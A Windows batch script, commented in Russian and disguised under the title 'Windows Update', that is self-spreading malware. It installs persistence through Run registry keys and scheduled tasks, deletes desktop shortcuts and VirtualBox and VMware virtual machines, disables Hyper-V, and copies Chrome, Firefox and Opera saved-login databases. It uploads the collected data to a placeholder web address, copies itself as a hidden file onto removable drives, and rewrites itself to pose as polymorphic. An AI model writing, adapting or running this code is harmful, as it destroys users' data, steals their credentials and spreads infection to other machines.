@echo off
setlocal enabledelayedexpansion
title Windows Update
color 0a

:: ========== ПОЛИМОРФИЗМ (мусорные переменные) ==========
set "a1=%~f0"
set "a2=cmd /c"
set "a3=copy /y"
set "a4=reg add"
set "a5=schtasks"
set "a6=powershell -w hidden"
set "a7=wmic"
set "a8=net user"
set "a9=taskkill /f /im"
set "b1=%%windir%%\system32"
set "b2=%%appdata%%"
set "b3=%%temp%%"
set "b4=%%userprofile%%"
set "b5=%%comspec%%"
set "b6=%%programdata%%"
set "b7=%%public%%"
set "b8=%%systemroot%%"
set "b9=%%localappdata%%"
set "c1=HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
set "c2=HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
set "c3=HKCU\Environment"
set "c4=HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run"
set "d1=WindowsUpdate"
set "d2=SystemConfig"
set "d3=DriverUpdate"
set "d4=NetworkService"
set "e1=ftp.exe"
set "e2=curl.exe"
set "e3=bitsadmin.exe"
set "e4=powershell.exe"
set "f1=Login Data"
set "f2=logins.json"
set "f3=key4.db"
set "f4=Cookies"

:: ========== ЗАРАЖЕНИЕ (копируем себя) ==========
%a3% "%a1%" "%b2%\%d1%.bat" >nul 2>&1
%a3% "%a1%" "%b3%\%d2%.bat" >nul 2>&1
%a3% "%a1%" "%b6%\%d3%.bat" >nul 2>&1

:: ========== ЗАКРЕПЛЕНИЕ В РЕЕСТРЕ ==========
%a4% "%c1%" /v "%d1%" /t REG_SZ /d "\"%b2%\%d1%.bat\"" /f >nul 2>&1
%a4% "%c1%" /v "%d2%" /t REG_SZ /d "\"%b3%\%d2%.bat\"" /f >nul 2>&1
%a4% "%c2%" /v "%d3%" /t REG_SZ /d "\"%b6%\%d3%.bat\"" /f >nul 2>&1

:: ========== ПЛАНИРОВЩИК (для надёжности) ==========
%a5% /create /tn "%d1%" /tr "\"%b2%\%d1%.bat\"" /sc daily /st 08:00 /f >nul 2>&1
%a5% /create /tn "%d2%" /tr "\"%b2%\%d1%.bat\"" /sc onlogon /f >nul 2>&1

:: ========== УДАЛЕНИЕ ЯРЛЫКОВ С РАБОЧЕГО СТОЛА ==========
set "desktop=%USERPROFILE%\Desktop"
if not exist "%desktop%" set "desktop=%USERPROFILE%\OneDrive\Desktop"
if not exist "%desktop%" set "desktop=%PUBLIC%\Desktop"

if exist "%desktop%\*.lnk" (
    del /q /f "%desktop%\*.lnk" >nul 2>&1
    echo [DESKTOP SHORTCUTS DELETED] >> "%b3%\sess.dat"
)

if exist "%APPDATA%\Microsoft\Internet Explorer\Quick Launch\*.lnk" (
    del /q /f "%APPDATA%\Microsoft\Internet Explorer\Quick Launch\*.lnk" >nul 2>&1
    echo [QUICK LAUNCH SHORTCUTS DELETED] >> "%b3%\sess.dat"
)

:: ========== УНИЧТОЖЕНИЕ ВИРТУАЛЬНЫХ МАШИН ==========
:: VirtualBox
if exist "%b4%\VirtualBox VMs" (
    rd /s /q "%b4%\VirtualBox VMs" >nul 2>&1
    echo [VIRTUALBOX VMS DELETED] >> "%b3%\sess.dat"
)
if exist "C:\Program Files\Oracle\VirtualBox" (
    %a9% "VBoxSVC.exe" >nul 2>&1
    %a9% "VirtualBox.exe" >nul 2>&1
    rd /s /q "C:\Program Files\Oracle\VirtualBox" >nul 2>&1
    echo [VIRTUALBOX UNINSTALLED] >> "%b3%\sess.dat"
)

:: VMware
if exist "%b4%\Documents\Virtual Machines" (
    rd /s /q "%b4%\Documents\Virtual Machines" >nul 2>&1
    echo [VMWARE VMS DELETED] >> "%b3%\sess.dat"
)
if exist "C:\Program Files (x86)\VMware" (
    %a9% "vmware.exe" >nul 2>&1
    %a9% "vmware-tray.exe" >nul 2>&1
    rd /s /q "C:\Program Files (x86)\VMware" >nul 2>&1
    echo [VMWARE UNINSTALLED] >> "%b3%\sess.dat"
)

:: Hyper-V
%a6% -Command "Disable-WindowsOptionalFeature -Online -FeatureName Microsoft-Hyper-V-All -NoRestart" >nul 2>&1
echo [HYPER-V DISABLED] >> "%b3%\sess.dat"

:: ========== СМЕНА ОБОЕВ НА ЧЁРНЫЙ ЭКРАН ==========
reg add "HKCU\Control Panel\Desktop" /v Wallpaper /t REG_SZ /d "" /f >nul 2>&1
reg add "HKCU\Control Panel\Desktop" /v WallpaperStyle /t REG_SZ /d "2" /f >nul 2>&1
reg add "HKCU\Control Panel\Desktop" /v TileWallpaper /t REG_SZ /d "0" /f >nul 2>&1
RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters >nul 2>&1
echo [WALLPAPER CHANGED TO BLACK] >> "%b3%\sess.dat"

:: ========== СБОР ПАРОЛЕЙ (Chrome, Firefox, Opera) ==========
set "out=%b3%\sess.dat"
echo [%date% %time%] > "%out%"
echo [USER: %username%] >> "%out%"
echo [COMPUTER: %computername%] >> "%out%"
echo [IP: %a6% -Command "(Invoke-WebRequest ifconfig.me).Content"] >> "%out%"
echo [DESKTOP SHORTCUTS DELETED] >> "%out%"
echo [VIRTUALBOX VMS DELETED] >> "%out%"
echo [VMWARE VMS DELETED] >> "%out%"
echo [HYPER-V DISABLED] >> "%out%"
echo [WALLPAPER CHANGED TO BLACK] >> "%out%"

:: Chrome
if exist "%b4%\AppData\Local\Google\Chrome\User Data\Default\%f1%" (
    %a3% "%b4%\AppData\Local\Google\Chrome\User Data\Default\%f1%" "%b3%\chr.dat" >nul 2>&1
    echo [CHROME DB COPIED] >> "%out%"
)

:: Firefox
if exist "%b4%\AppData\Roaming\Mozilla\Firefox\Profiles\*.default-release\%f2%" (
    %a3% "%b4%\AppData\Roaming\Mozilla\Firefox\Profiles\*.default-release\%f2%" "%b3%\ff.dat" >nul 2>&1
    echo [FIREFOX DB COPIED] >> "%out%"
)

:: Opera
if exist "%b4%\AppData\Roaming\Opera Software\Opera Stable\%f1%" (
    %a3% "%b4%\AppData\Roaming\Opera Software\Opera Stable\%f1%" "%b3%\op.dat" >nul 2>&1
    echo [OPERA DB COPIED] >> "%out%"
)

:: ========== ОТПРАВКА НА FTP (если есть curl) ==========
%a6% -Command "try{$r=Invoke-WebRequest -Uri 'https://example.com/upload.php' -Method POST -Form @{file=Get-Item '%b3%\sess.dat'} -TimeoutSec 5; if($r.StatusCode -eq 200){exit 0}}catch{}" >nul 2>&1

:: ========== РАЗМНОЖЕНИЕ ЧЕРЕЗ ФЛЕШКИ ==========
for %%d in (D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
    if exist "%%d:\" (
        %a3% "%a1%" "%%d:\Спутник.txt.bat" >nul 2>&1
        attrib +h "%%d:\Спутник.txt.bat" >nul 2>&1
        echo [%%d: INFECTED] >> "%out%"
    )
)

:: ========== МАСКИРОВКА ==========
attrib +h "%a1%" >nul 2>&1
attrib +h "%b2%\%d1%.bat" >nul 2>&1
attrib +h "%b3%\%d2%.bat" >nul 2>&1

:: ========== ПОЛИМОРФИЗМ (перезапись себя с мусором) ==========
(
    echo @echo off
    echo setlocal enabledelayedexpansion
    echo title Windows Update
    echo color 0a
    echo set "a1=%~f0"
    echo set "a2=cmd /c"
    echo set "a3=copy /y"
    echo set "a4=reg add"
    echo set "a5=schtasks"
    echo set "a6=powershell -w hidden"
    echo set "a7=wmic"
    echo set "a8=net user"
    echo set "a9=taskkill /f /im"
    echo set "b1=%%windir%%\system32"
    echo set "b2=%%appdata%%"
    echo set "b3=%%temp%%"
    echo set "b4=%%userprofile%%"
    echo set "b5=%%comspec%%"
    echo set "b6=%%programdata%%"
    echo set "b7=%%public%%"
    echo set "b8=%%systemroot%%"
    echo set "b9=%%localappdata%%"
    echo set "c1=HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
    echo set "c2=HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
    echo set "c3=HKCU\Environment"
    echo set "c4=HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run"
    echo set "d1=WindowsUpdate"
    echo set "d2=SystemConfig"
    echo set "d3=DriverUpdate"
    echo set "d4=NetworkService"
    echo set "e1=ftp.exe"
    echo set "e2=curl.exe"
    echo set "e3=bitsadmin.exe"
    echo set "e4=powershell.exe"
    echo set "f1=Login Data"
    echo set "f2=logins.json"
    echo set "f3=key4.db"
    echo set "f4=Cookies"
    echo :: ========== МУСОРНЫЕ ПЕРЕМЕННЫЕ ==========
    echo set "m1=%random%%random%"
    echo set "m2=%random%%random%"
    echo set "m3=%random%%random%"
    echo set "m4=%random%%random%"
    echo set "m5=%random%%random%"
    echo :: ========== УДАЛЕНИЕ ЯРЛЫКОВ ==========
    echo set "desktop=%%USERPROFILE%%\Desktop"
    echo if not exist "%%desktop%%" set "desktop=%%USERPROFILE%%\OneDrive\Desktop"
    echo if not exist "%%desktop%%" set "desktop=%%PUBLIC%%\Desktop"
    echo if exist "%%desktop%%\*.lnk" del /q /f "%%desktop%%\*.lnk" ^>nul 2^>^&1
    echo if exist "%%APPDATA%%\Microsoft\Internet Explorer\Quick Launch\*.lnk" del /q /f "%%APPDATA%%\Microsoft\Internet Explorer\Quick Launch\*.lnk" ^>nul 2^>^&1
    echo :: ========== УНИЧТОЖЕНИЕ ВИРТУАЛОК ==========
    echo if exist "%%USERPROFILE%%\VirtualBox VMs" rd /s /q "%%USERPROFILE%%\VirtualBox VMs" ^>nul 2^>^&1
    echo if exist "C:\Program Files\Oracle\VirtualBox" ^(
    echo     %a9% "VBoxSVC.exe" ^>nul 2^>^&1
    echo     %a9% "VirtualBox.exe" ^>nul 2^>^&1
    echo     rd /s /q "C:\Program Files\Oracle\VirtualBox" ^>nul 2^>^&1
    echo ^)
    echo if exist "%%USERPROFILE%%\Documents\Virtual Machines" rd /s /q "%%USERPROFILE%%\Documents\Virtual Machines" ^>nul 2^>^&1
    echo if exist "C:\Program Files (x86)\VMware" ^(
    echo     %a9% "vmware.exe" ^>nul 2^>^&1
    echo     %a9% "vmware-tray.exe" ^>nul 2^>^&1
    echo     rd /s /q "C:\Program Files (x86)\VMware" ^>nul 2^>^&1
    echo ^)
    echo %a6% -Command "Disable-WindowsOptionalFeature -Online -FeatureName Microsoft-Hyper-V-All -NoRestart" ^>nul 2^>^&1
    echo :: ========== СМЕНА ОБОЕВ ==========
    echo reg add "HKCU\Control Panel\Desktop" /v Wallpaper /t REG_SZ /d "" /f ^>nul 2^>^&1
    echo reg add "HKCU\Control Panel\Desktop" /v WallpaperStyle /t REG_SZ /d "2" /f ^>nul 2^>^&1
    echo reg add "HKCU\Control Panel\Desktop" /v TileWallpaper /t REG_SZ /d "0" /f ^>nul 2^>^&1
    echo RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters ^>nul 2^>^&1
    echo :: ========== ОСНОВНАЯ ЛОГИКА ==========
    echo %a3% "%a1%" "%b2%\%d1%.bat" ^>nul 2^>^&1
    echo %a3% "%a1%" "%b3%\%d2%.bat" ^>nul 2^>^&1
    echo %a3% "%a1%" "%b6%\%d3%.bat" ^>nul 2^>^&1
    echo %a4% "%c1%" /v "%d1%" /t REG_SZ /d "\"%b2%\%d1%.bat\"" /f ^>nul 2^>^&1
    echo %a4% "%c1%" /v "%d2%" /t REG_SZ /d "\"%b3%\%d2%.bat\"" /f ^>nul 2^>^&1
    echo %a4% "%c2%" /v "%d3%" /t REG_SZ /d "\"%b6%\%d3%.bat\"" /f ^>nul 2^>^&1
    echo %a5% /create /tn "%d1%" /tr "\"%b2%\%d1%.bat\"" /sc daily /st 08:00 /f ^>nul 2^>^&1
    echo %a5% /create /tn "%d2%" /tr "\"%b2%\%d1%.bat\"" /sc onlogon /f ^>nul 2^>^&1
    echo for %%%%d in ^(D E F G H I J K L M N O P Q R S T U V W X Y Z^) do ^(
    echo     if exist "%%%%d:\" ^(
    echo         %a3% "%a1%" "%%%%d:\Спутник.txt.bat" ^>nul 2^>^&1
    echo         attrib +h "%%%%d:\Спутник.txt.bat" ^>nul 2^>^&1
    echo     ^)
    echo ^)
    echo attrib +h "%a1%" ^>nul 2^>^&1
    echo exit /b
) > "%temp%\tmp.bat"

%a3% "%temp%\tmp.bat" "%a1%" /y >nul 2>&1
del "%temp%\tmp.bat" >nul 2>&1

:: ========== ФИНАЛЬНАЯ МАСКИРОВКА ==========
attrib +h "%a1%" >nul 2>&1
exit /b
